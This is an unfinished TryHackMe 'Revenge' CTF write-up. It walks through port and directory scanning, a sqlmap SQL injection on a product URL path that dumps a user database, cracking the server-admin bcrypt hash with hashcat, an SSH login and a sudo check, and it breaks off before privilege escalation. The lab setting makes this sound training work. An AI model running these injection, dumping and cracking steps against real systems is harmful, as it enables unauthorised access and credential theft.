# Try Hack Me - Revenge
# Author: Atharva Bordavekar
# Difficulty: Medium
# Points: 
# Vulnerabilities: SQLi, Credential Theft, Hash cracking, Command injection in systemd service file

# Phase 1 - Reconnaissance:

port scan:

```bash
nmap -p- --min-rate=1000 <target_ip>
```
`PORT   STATE SERVICE`

`22/tcp open  ssh`

`80/tcp open  http`

so it is a classic web enumeration CTF. lets start fuzzing the web directories.

```bash
gobuster dir -u http://<target_ip> -w /usr/share/wordlists/dirb/common.txt 
```
`admin                (Status: 200) [Size: 4983]`

`contact              (Status: 200) [Size: 6906]`

`index                (Status: 200) [Size: 8541]`

`login                (Status: 200) [Size: 4980]`

`products             (Status: 200) [Size: 7254]`

`static               (Status: 301) [Size: 178] [--> http://10.49.175.150/static/]`


the /admin and /login pages were my initial attack vectors but after hours of manual and automated enumeration, i could not find any vulnerability. tried IDOR, SQLis, XSS aswell as failed SSRF attempts but nothing worked. 

gave a sqlmap a spin to check whether i could find any databases. i tried to inject the "action" parameter in the /admin and /login field but both were unsuccessul. thats when i went back to the website to carry out some more manual enumeration.

at the /products directory, something unusual was found. 

![products]()

here the page was changing with a change in the sub-directories of /products and the pattern was predictable. this must be the actual attack vector.

`NOTE: The vulnerability is in the URL path segment (not a traditional ?key=value parameter).`

```bash
sqlmap -u http://<target_ip>/products/1 --dbs --batch
```
![databasebetter]()

this revealed an entire database of the website and an interesting table was revealed which is named "duckyinc".

```bash
sqlmap -u http://<target_ip>/products/1 --batch -D duckyinc --tables
```
this revealed all the tables present in the duckyinc database. lets now dump all the contents of these tables using the --dump flag instead of the --tables flag

```bash
sqlmap -u http://<target_ip>/products/1 --batch -D duckyinc --dump
```

now we have the credentials of the users along with the system_users. the username is in plaintext while the passwords are hashed. lets use online as well as offline tools to identify the hash type. in the `users` table the flag1 is found. our primary target will be the `server-admin` . i used the online hash identifier and found the exact hash-type. 

![hashidentifier]()

lets use hashcat to crack the hash.

```bash
# first save the hash in a file named admin.hash
hashcat -m 3200 -a 0 admin.hash /usr/share/wordlists/rockyou.txt
```
within a few minutes, the hash is cracked and we get the password. lets ssh into the machine with username as `server-admin`

```bash
ssh server-admin@<target_ip> 

# enter the password when prompted
```
we have access to the ssh of the machine now. the `flag2` is present in the home directory of the server-admin. lets find out whether `server-admin` has any sudo privileges or not.

```bash 
sudo -l
```
![sudoprivileges]()

i used AI to research about this type of privilege escalation and found out some key insights.

# TO BE CONTINUED TOMORROW 
